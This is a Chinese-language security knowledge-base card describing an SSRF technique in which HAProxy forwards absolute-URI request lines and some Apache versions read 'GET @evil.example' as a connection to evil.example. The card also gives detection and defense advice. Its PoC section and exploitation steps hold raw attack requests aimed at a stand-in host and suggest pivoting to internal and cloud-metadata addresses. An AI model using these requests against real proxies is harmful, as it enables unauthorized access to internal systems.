---
id: web-generic-ssrf-haproxy-absolute-uri-apache-host-routing
title: HAProxy 按 Host 路由却不解析 Absolute-URI：请求行 http://other/ 原样转发，后端 Apache 按请求行主机解析（@evil.com 成 userinfo）改连任意主机
type: scenario
domain: web
path: web/generic/ssrf
technique: haproxy-absolute-uri-apache-host-routing-ssrf
tags:
- ssrf
- haproxy
- apache
- reverse-proxy
- absolute-uri
- request-line
- userinfo
- routing
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-17'
verification:
  verified_by: V1340
  verified_at: '2026-12-17T01:17:20+08:00'
  notes: V1340 已对照原文全文核对：HAProxy hdr(host) ACL 配置、Absolute-URI 原样透传、GET @evil.com 被某些版本 Apache 解析为 http://backend_server@evil.com 的 SSRF 描述均与原文一致；原文未给具体版本号，卡片亦如实注明，未设置受影响版本；dedup new 复核成立。未实机复现。
url: /docs/web/generic/ssrf/web-generic-ssrf-haproxy-absolute-uri-apache-host-routing/
draft: false
kb_aliases:
- HAProxy Absolute URI 绕过
- 绝对 URI 请求行 SSRF
- Apache @evil.com userinfo
- 反向代理 Absolute-URI 路由绕过
---

## 一句话结论

HAProxy 等反向代理按 `Host` 头选择后端，但不支持也不解析请求行中的 Absolute-URI，会把 `GET http://unsafe-value/path/ HTTP/1.1` 原样转发给按 Host 选定的后端；某些版本的 Apache 会从绝对 URI 中解析主机，攻击者用 `GET @evil.com HTTP/1.1` 让 Apache 把它当作 `http://backend_server@evil.com`（backend_server 成为 userinfo），实际连接到 evil.com，造成路由绕过与 SSRF。

## 原理

- HTTP 请求行的 request-target 可以是 origin-form（`/path`）或 absolute-form（`http://host/path`）。反向代理通常按 `Host` 头（而非请求行里的主机）选择后端。
- HAProxy 不支持 Absolute-URI：收到 `GET http://unsafe-value/path/ HTTP/1.1` 时不解析请求行里的主机，仍按 `Host: example1.com` 命中 ACL 并转发到 example1_backend，但请求行（含绝对 URI）被原样发给后端。
- 多数 Web 服务器对绝对 URI 里的主机不做路由（Nginx、Varnish 等），但原文指出某些版本的 Apache 会从 `ProxyPass` 解析出请求行中的主机值：`GET @evil.com HTTP/1.1` 被 Apache 视为 `http://backend_server@evil.com`，按 URL 语法 `backend_server` 是 userinfo、真正的主机是 `evil.com`，Apache 于是向 evil.com 发起请求（原文称可导致 SSRF）。
- 由此攻击者可以绕过前端“只能访问被 Host 选中的那台后端”的路由限制，或让代理以自身身份连接任意外部/内网主机。

## 触发条件

- 前端反向代理（HAProxy）按 Host 头做后端路由，且不解析/拒绝 Absolute-URI 请求行，会原样透传。
- 后端为某些版本的 Apache（原文未给出具体版本），其代理解析会采用请求行绝对 URI 中的主机。
- 攻击者能构造非 origin-form 的请求行（Burp/curl 自定义 request-target）。
- 代理到目标主机网络可达。

## 利用步骤

1. 确认目标前面是 HAProxy 类按 Host 路由的代理（Host 决定后端）。
2. 发送 `GET http://unsafe-value/path/ HTTP/1.1` 且 `Host: example1.com`，观察 Host 对应的后端是否收到以绝对 URI 形式转发的请求。
3. 若后端为 Apache，发送 `GET @evil.example HTTP/1.1`（或 `GET http://backend@evil.example/ HTTP/1.1`），在 evil.example 侧观察代理是否发来回连（可用 Collaborator）。
4. 把 evil.example 换成内网地址/云元数据地址，验证内网可达与危害。

## PoC

```haproxy
frontend http-in
    acl host_example1 hdr(host) -i example1.com
    use_backend example1_backend if host_example1

backend example1_backend
    server server1 192.168.78.1:9999 maxconn 32
```

```http
GET http://unsafe-value/path/ HTTP/1.1
Host: example1.com

# HAProxy 按 Host 选到 example1_backend，Absolute-URI 原样转发

GET @evil.example HTTP/1.1
Host: example1.com

# 某些版本 Apache 解析为 http://backend_server@evil.example → 实际请求 evil.example
```

说明：仅用于授权测试；未对真实站点执行。

## 变体与关联

- 关联：[[web-generic-ssrf-host-header-routing-ssrf]]（Host 头路由型 SSRF 与绝对 URL 解析差异）；[[web-generic-ssrf-cracking-the-lens-uribuilder-raw-uri-userinfo-bypass]]（另一组件上请求行 `@host` userinfo 混淆）；[[web-generic-host-header-validation-bypass-ambiguity]]。
- 边界：Nginx、Varnish 等大多数代理不会因绝对 URI 改换目标；原文明确该利用对 Apache 某些版本成立，未给版本号，故 confidence 为 medium。

## 检测与防御

- 检测：请求行不是以 `/` 开头的 origin-form（含 `http://`、`@`）；代理日志中 request-target 主机与 Host 头不一致。
- 防御：前端代理只接受 origin-form 请求行并拒绝 absolute-form；统一 Host 与请求行主机的校验；不让后端按请求行主机解析；出站访问白名单与禁止代理出网到内网/元数据地址。
